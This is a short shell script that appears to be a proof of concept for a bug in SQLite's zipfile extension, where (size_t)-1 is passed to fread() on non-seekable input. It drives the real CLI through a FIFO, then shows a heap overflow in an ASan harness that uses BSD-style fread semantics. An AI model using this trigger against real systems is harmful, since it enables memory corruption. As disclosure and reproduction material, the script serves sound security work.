#!/bin/sh
# ZIP-01 PoC: zipfile.c passes (size_t)-1 to fread() for non-seekable files.
# Tested on sqlite/sqlite master f287777 (2026-12-06).
#
# Usage: ./run_zip01_poc.sh /path/to/sqlite3
#   Part 1 runs the real CLI. On Linux (glibc/musl) the kernel rejects the
#          ~SIZE_MAX read, so it prints "error in fread()" and nothing is overflowed.
#   Part 2 builds an ASan harness in which zipfile.c's fread() has the chunked
#          FreeBSD/macOS libc semantics, and shows the heap overflow.
set -u
S=${1:?usage: $0 /path/to/sqlite3}
HERE=$(cd "$(dirname "$0")" && pwd)

echo "===== Part 1: real CLI, FIFO input (300 KiB) ====="
W=$(mktemp -d); mkfifo "$W/fifo"
( head -c 307200 /dev/zero | tr '\0' 'A' > "$W/fifo" ) &
if command -v strace >/dev/null; then
  strace -e trace=lseek,read,readv -o "$W/st" "$S" :memory: "select * from zipfile('$W/fifo');"
  grep -E "lseek|read\(.*= -1|readv" "$W/st" | grep -v '"' | tail -4
else
  "$S" :memory: "select * from zipfile('$W/fifo');"
fi
wait

echo; echo "===== Part 2: ASan harness, BSD-style fread() ====="
"$HERE/build_zip01_harness.sh" >/dev/null
head -c 307200 /dev/zero | tr '\0' 'A' | "$HERE/zip01_harness" /dev/stdin 2>&1 \
  | grep -E "ERROR: AddressSanitizer|WRITE of size|#[0-9] .*(zipfile|fread)|is located|zipfileConnect" | head -12
